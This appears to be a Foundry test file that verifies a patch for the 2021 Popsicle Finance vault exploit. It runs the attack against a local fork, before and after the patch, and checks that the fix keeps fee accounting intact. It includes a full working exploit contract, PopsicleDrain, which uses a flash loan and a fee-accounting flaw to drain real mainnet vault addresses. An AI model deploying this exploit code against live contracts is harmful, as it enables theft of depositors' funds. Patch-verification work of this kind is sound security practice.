// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Popsicle Finance (Sorbetto Fragola) exploit, Aug 2021.
//
// The fix (patch/fix.diff), applied to the verified SorbettoFragola source:
//   1. an override of `_beforeTokenTransfer` runs `_updateFeesReward(from)` and
//      `_updateFeesReward(to)` before PLP shares move between two holders, so the
//      recipient's reward debt (token{0,1}PerSharePaid) is set to the current
//      accumulator instead of staying at 0;
//   2. `_updateFeesReward` writes `userInfo[account]` instead of `userInfo[msg.sender]`,
//      so the ledger can be synced for an account other than the caller (the hook
//      needs this; deposit/withdraw/collectFees always pass msg.sender, unchanged).
// The patched runtimes in patch/runtime/<address>.hex are the patched source compiled
// with the on-chain contract's exact compiler settings, immutables carried over; they
// are built by crypto-training's scripts/build-poc-patch.mjs and are the same code the
// EVM Playground runs in "Patched" mode.
//
// The attack is the Playground's exploit (the DeFiHackLabs test's inline attack, run
// against the two USDC/WETH vaults), copied below so it can run against both versions.
//
// Run offline: _shared/run_poc.sh 2021-08-Popsicle_exp --match-path test/Popsicle_patch.sol -vv

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPopsicle {
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function collectFees(uint256 amount0, uint256 amount1) external;
    function deposit(uint256 amount0Desired, uint256 amount1Desired)
        external
        payable
        returns (uint256 shares, uint256 amount0, uint256 amount1);
    function token0() external view returns (address);
    function token1() external view returns (address);
    function pool() external view returns (address);
    function tickLower() external view returns (int24);
    function tickUpper() external view returns (int24);
    function userInfo(address)
        external
        view
        returns (uint256 token0Rewards, uint256 token1Rewards, uint256 token0PerSharePaid, uint256 token1PerSharePaid);
    function withdraw(uint256 shares) external returns (uint256 amount0, uint256 amount1);
    function transfer(address, uint256) external returns (bool);
    function token0PerShareStored() external view returns (uint256);
    function token1PerShareStored() external view returns (uint256);
}

interface IUniV3Pool {
    function positions(bytes32 key)
        external
        view
        returns (uint128 liquidity, uint256, uint256, uint128, uint128);
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data)
        external
        returns (int256 amount0, int256 amount1);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

interface IAaveFlashloan {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

// ---- The attack: the Playground's PopsicleDrain, logic unchanged ----------------

contract TokenVault {
    function transfer(address _asset, address _to) external {
        uint256 bal = IERC20(_asset).balanceOf(address(this));
        if (bal > 0) IERC20(_asset).transfer(_to, bal);
    }

    function executeCall(address target, bytes calldata dataTocall) external returns (bool succ) {
        (succ,) = target.call(dataTocall);
    }
}

contract PopsicleDrain {
    using SafeERC20 for IERC20;

    address constant ATTACKER = 0xf9E3D08196F76f5078882d98941b71C0884BEa52;
    IAaveFlashloan constant aaveV2 = IAaveFlashloan(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);

    address constant _usdc = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant _weth = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    uint256 constant usdcFlash = 30_000_000 * 1e6;
    uint256 constant ethFlash = 13_000 ether;

    address[] assetsArr;
    uint256[] amountsArr;
    uint256[] modesArr;

    TokenVault receiver1;
    TokenVault receiver2;

    address[] vaultsArr;

    constructor() {
        receiver1 = new TokenVault();
        receiver2 = new TokenVault();

        assetsArr = [_usdc, _weth];
        amountsArr = [usdcFlash, ethFlash];
        modesArr = new uint256[](2);

        vaultsArr = [
            0xd63b340F6e9CCcF0c997c83C8d036fa53B113546, // USDC/WETH vault
            0x6f3F35a268B3af45331471EABF3F9881b601F5aA // USDC/WETH vault
        ];
    }

    function run() external {
        aaveV2.flashLoan(address(this), assetsArr, amountsArr, modesArr, address(this), new bytes(0), 0);
        IERC20(_usdc).safeTransfer(ATTACKER, IERC20(_usdc).balanceOf(address(this)));
    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external payable returns (bool) {
        attackLogic();
        for (uint256 i = 0; i < assets.length; i++) {
            IERC20(assets[i]).forceApprove(address(aaveV2), amounts[i] + premiums[i]);
        }
        return true;
    }

    function attackLogic() internal {
        for (uint256 i = 0; i < vaultsArr.length; i++) {
            IPopsicle vault = IPopsicle(vaultsArr[i]);
            IERC20(vault.token0()).forceApprove(vaultsArr[i], type(uint256).max);
            IERC20(vault.token1()).forceApprove(vaultsArr[i], type(uint256).max);
            vault.deposit(IERC20(vault.token0()).balanceOf(address(this)), IERC20(vault.token1()).balanceOf(address(this)));
            drainVault(vaultsArr[i]);
        }
        claimFundsFromReceivers();
    }

    function claimFundsFromReceivers() internal {
        for (uint256 i = 0; i < assetsArr.length; i++) {
            receiver1.transfer(assetsArr[i], address(this));
            receiver2.transfer(assetsArr[i], address(this));
        }
    }

    function drainVault(address _vault) internal {
        transferAround(_vault);
        claimFees(_vault);
    }

    function claimFees(address _vault) internal {
        IPopsicle(_vault).withdraw(IPopsicle(_vault).balanceOf(address(this)));
        (uint256 token0feesr1, uint256 token1feesr1,,) = IPopsicle(_vault).userInfo(address(receiver1));
        receiver1.executeCall(_vault, abi.encodeWithSelector(IPopsicle.collectFees.selector, token0feesr1, token1feesr1));
        (uint256 token0feesr2, uint256 token1feesr2) = (
            IERC20(address(IPopsicle(_vault).token0())).balanceOf(_vault),
            IERC20(address(IPopsicle(_vault).token1())).balanceOf(_vault)
        );
        receiver2.executeCall(_vault, abi.encodeWithSelector(IPopsicle.collectFees.selector, token0feesr2, token1feesr2));
    }

    function transferAround(address _vault) internal {
        IERC20 asset = IERC20(_vault);
        uint256 bal = asset.balanceOf(address(this));
        IPopsicle(_vault).collectFees(0, 0);
        asset.transfer(address(receiver1), bal);
        receiver1.executeCall(_vault, abi.encodeWithSelector(IPopsicle.collectFees.selector, 0, 0));
        receiver1.transfer(_vault, address(receiver2));
        receiver2.executeCall(_vault, abi.encodeWithSelector(IPopsicle.collectFees.selector, 0, 0));
        receiver2.transfer(_vault, address(this));
        IPopsicle(_vault).collectFees(0, 0);
    }
}

library SafeERC20 {
    function safeTransfer(IERC20 token, address to, uint256 value) internal {
        (bool success, bytes memory data) =
            address(token).call(abi.encodeWithSelector(IERC20.transfer.selector, to, value));
        require(success && (data.length == 0 || abi.decode(data, (bool))), "SafeERC20: transfer failed");
    }

    function forceApprove(IERC20 token, address spender, uint256 value) internal {
        (bool success, bytes memory data) =
            address(token).call(abi.encodeWithSelector(IERC20.approve.selector, spender, value));
        require(success && (data.length == 0 || abi.decode(data, (bool))), "SafeERC20: approve failed");
    }
}

/// Minimal Uniswap V3 swapper, used only to make the pool earn trading fees.
contract Swapper {
    function swap(IUniV3Pool pool, bool zeroForOne, int256 amount) external {
        uint160 limit = zeroForOne ? 4295128740 : 1461446703485210103287273052203988822378723970341;
        pool.swap(address(this), zeroForOne, amount, limit, "");
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        if (amount0Delta > 0) IERC20(IUniV3Pool(msg.sender).token0()).transfer(msg.sender, uint256(amount0Delta));
        if (amount1Delta > 0) IERC20(IUniV3Pool(msg.sender).token1()).transfer(msg.sender, uint256(amount1Delta));
    }
}

contract PopsiclePatchTest is Test {
    address constant ATTACKER = 0xf9E3D08196F76f5078882d98941b71C0884BEa52;
    address constant VAULT_A = 0xd63b340F6e9CCcF0c997c83C8d036fa53B113546;
    address constant VAULT_B = 0x6f3F35a268B3af45331471EABF3F9881b601F5aA;
    IERC20 constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 constant WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    string constant PATCHED_A = "patch/runtime/0xd63b340f6e9cccf0c997c83c8d036fa53b113546.hex";
    string constant PATCHED_B = "patch/runtime/0x6f3f35a268b3af45331471eabf3f9881b601f5aa.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 12_955_000);
        vm.label(VAULT_A, "SorbettoFragola USDC/WETH A");
        vm.label(VAULT_B, "SorbettoFragola USDC/WETH B");
    }

    function _applyPatch() internal {
        vm.etch(VAULT_A, vm.parseBytes(vm.trim(vm.readFile(PATCHED_A))));
        vm.etch(VAULT_B, vm.parseBytes(vm.trim(vm.readFile(PATCHED_B))));
    }

    function _positionLiquidity(address vault) internal view returns (uint128 liq) {
        IPopsicle v = IPopsicle(vault);
        bytes32 key = keccak256(abi.encodePacked(vault, v.tickLower(), v.tickUpper()));
        (liq,,,,) = IUniV3Pool(v.pool()).positions(key);
    }

    function _deployDrain() internal returns (PopsicleDrain drain) {
        vm.prank(ATTACKER);
        drain = new PopsicleDrain();
    }

    /// Control: the unpatched vaults are drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsVaults() public {
        uint128 liqA = _positionLiquidity(VAULT_A);
        uint128 liqB = _positionLiquidity(VAULT_B);
        uint256 b0 = USDC.balanceOf(VAULT_B);
        uint256 b1 = WETH.balanceOf(VAULT_B);
        PopsicleDrain drain = _deployDrain();
        drain.run();
        uint256 profit = USDC.balanceOf(ATTACKER);
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", profit, 6);
        emit log_named_uint("vulnerable: vault A position liquidity before", liqA);
        emit log_named_uint("vulnerable: vault A position liquidity after ", _positionLiquidity(VAULT_A));
        emit log_named_uint("vulnerable: vault B position liquidity before", liqB);
        emit log_named_uint("vulnerable: vault B position liquidity after ", _positionLiquidity(VAULT_B));
        emit log_named_decimal_uint("vulnerable: vault B USDC before", b0, 6);
        emit log_named_decimal_uint("vulnerable: vault B USDC after ", USDC.balanceOf(VAULT_B), 6);
        emit log_named_decimal_uint("vulnerable: vault B WETH before", b1, 18);
        emit log_named_decimal_uint("vulnerable: vault B WETH after ", WETH.balanceOf(VAULT_B), 18);
        assertGt(profit, 2_000_000e6, "vulnerable vaults should be drained");
        assertLt(_positionLiquidity(VAULT_A), liqA, "vault A liquidity burned");
        assertLt(USDC.balanceOf(VAULT_B), b0, "vault B idle USDC taken");
    }

    /// Patched: the bounced shares earn nothing, the flash loan cannot be repaid, the
    /// whole attack reverts and both vaults keep their Uniswap V3 liquidity.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint128 liqA = _positionLiquidity(VAULT_A);
        uint128 liqB = _positionLiquidity(VAULT_B);
        uint256 supplyA = IPopsicle(VAULT_A).totalSupply();
        uint256 supplyB = IPopsicle(VAULT_B).totalSupply();
        uint256 idleB = USDC.balanceOf(VAULT_B);
        PopsicleDrain drain = _deployDrain();

        vm.expectRevert(bytes("SafeERC20: low-level call failed"));
        drain.run();

        emit log_named_decimal_uint("patched: attacker USDC", USDC.balanceOf(ATTACKER), 6);
        emit log_named_uint("patched: vault A position liquidity", _positionLiquidity(VAULT_A));
        emit log_named_uint("patched: vault B position liquidity", _positionLiquidity(VAULT_B));
        assertEq(USDC.balanceOf(ATTACKER), 0, "attacker gets nothing");
        assertEq(_positionLiquidity(VAULT_A), liqA, "vault A liquidity untouched");
        assertEq(_positionLiquidity(VAULT_B), liqB, "vault B liquidity untouched");
        assertEq(IPopsicle(VAULT_A).totalSupply(), supplyA);
        assertEq(IPopsicle(VAULT_B).totalSupply(), supplyB);
        assertEq(USDC.balanceOf(VAULT_B), idleB, "vault B idle USDC untouched");
    }

    /// Patched: the root cause in isolation. A fresh recipient of PLP shares starts with
    /// the current reward debt, so collectFees(0,0) credits it nothing.
    function test_patched_transferredSharesEarnNoPastFees() public {
        _applyPatch();
        IPopsicle vault = IPopsicle(VAULT_A);
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 shares = _deposit(vault, alice, 1_000_000e6, 400 ether);

        vm.prank(alice);
        vault.transfer(bob, shares);
        (uint256 r0, uint256 r1, uint256 paid0, uint256 paid1) = vault.userInfo(bob);
        assertEq(paid0, vault.token0PerShareStored(), "bob's debt synced on transfer (token0)");
        assertEq(paid1, vault.token1PerShareStored(), "bob's debt synced on transfer (token1)");

        vm.prank(bob);
        vault.collectFees(0, 0);
        (r0, r1,,) = vault.userInfo(bob);
        emit log_named_uint("patched: bob token0Rewards after transfer + collectFees(0,0)", r0);
        emit log_named_uint("patched: bob token1Rewards after transfer + collectFees(0,0)", r1);
        assertEq(r0, 0, "no phantom token0 fees");
        assertEq(r1, 0, "no phantom token1 fees");

        // Bob can still redeem the shares he holds.
        uint256 usdcBefore = USDC.balanceOf(bob);
        vm.prank(bob);
        (uint256 a0, uint256 a1) = vault.withdraw(shares);
        assertGt(a0 + a1, 0);
        assertEq(USDC.balanceOf(bob) - usdcBefore, vault.token0() == address(USDC) ? a0 : a1);
    }

    /// Patched: fee distribution still works. Fees earned while Alice holds are kept by
    /// Alice when she transfers her shares, Bob only earns fees from after the transfer,
    /// and both can claim them.
    function test_patched_feesFollowHoldingPeriod() public {
        _applyPatch();
        IPopsicle vault = IPopsicle(VAULT_A);
        IUniV3Pool pool = IUniV3Pool(vault.pool());
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 shares = _deposit(vault, alice, 1_000_000e6, 400 ether);

        Swapper swapper = new Swapper{salt: bytes32(uint256(0x5ca1ab1e))}(); // CREATE2: the dump already has code at CREATE addresses
        deal(address(USDC), address(swapper), 2_000_000e6);
        deal(address(WETH), address(swapper), 1_000 ether);
        bool usdcIs0 = pool.token0() == address(USDC);

        // Period 1: Alice holds all her shares; the pool earns fees.
        _roundTrip(swapper, pool, usdcIs0);
        vm.prank(alice);
        vault.transfer(bob, shares / 2); // syncs Alice and Bob first
        (uint256 a0, uint256 a1,,) = vault.userInfo(alice);
        (uint256 b0, uint256 b1,,) = vault.userInfo(bob);
        emit log_named_uint("patched: alice rewards after period 1 (token0)", a0);
        emit log_named_uint("patched: alice rewards after period 1 (token1)", a1);
        assertGt(a0 + a1, 0, "alice earned fees in period 1");
        assertEq(b0 + b1, 0, "bob earned nothing for period 1");

        // Period 2: both hold half; both earn.
        _roundTrip(swapper, pool, usdcIs0);
        vm.prank(bob);
        vault.collectFees(0, 0);
        (b0, b1,,) = vault.userInfo(bob);
        emit log_named_uint("patched: bob rewards after period 2 (token0)", b0);
        emit log_named_uint("patched: bob rewards after period 2 (token1)", b1);
        assertGt(b0 + b1, 0, "bob earned fees in period 2");
        vm.prank(alice);
        vault.collectFees(0, 0);
        (uint256 a0b, uint256 a1b,,) = vault.userInfo(alice);
        assertGe(a0b, a0);
        assertGe(a1b, a1);
        // Alice earned period 1 on all shares plus period 2 on half: more than Bob.
        assertGt(a0b + a1b, b0 + b1);

        // Both claim what they are owed.
        uint256 aliceUsdc = USDC.balanceOf(alice);
        vm.prank(alice);
        vault.collectFees(a0b, a1b);
        assertEq(USDC.balanceOf(alice) - aliceUsdc, usdcIs0 ? a0b : a1b, "alice paid her USDC fees");
        uint256 bobUsdc = USDC.balanceOf(bob);
        vm.prank(bob);
        vault.collectFees(b0, b1);
        assertEq(USDC.balanceOf(bob) - bobUsdc, usdcIs0 ? b0 : b1, "bob paid his USDC fees");
    }

    function _deposit(IPopsicle vault, address user, uint256 usdcAmt, uint256 wethAmt) internal returns (uint256 shares) {
        deal(address(USDC), user, usdcAmt);
        deal(address(WETH), user, wethAmt);
        vm.startPrank(user);
        USDC.approve(address(vault), type(uint256).max);
        WETH.approve(address(vault), type(uint256).max);
        bool usdcIs0 = vault.token0() == address(USDC);
        (shares,,) = usdcIs0 ? vault.deposit(usdcAmt, wethAmt) : vault.deposit(wethAmt, usdcAmt);
        vm.stopPrank();
        assertEq(vault.balanceOf(user), shares);
    }

    // Swap USDC -> WETH and back so the pool earns fees and the price returns near where it was.
    function _roundTrip(Swapper swapper, IUniV3Pool pool, bool usdcIs0) internal {
        uint256 wethBefore = WETH.balanceOf(address(swapper));
        swapper.swap(pool, usdcIs0, int256(1_000_000e6));
        uint256 wethGot = WETH.balanceOf(address(swapper)) - wethBefore;
        swapper.swap(pool, !usdcIs0, int256(wethGot));
    }
}
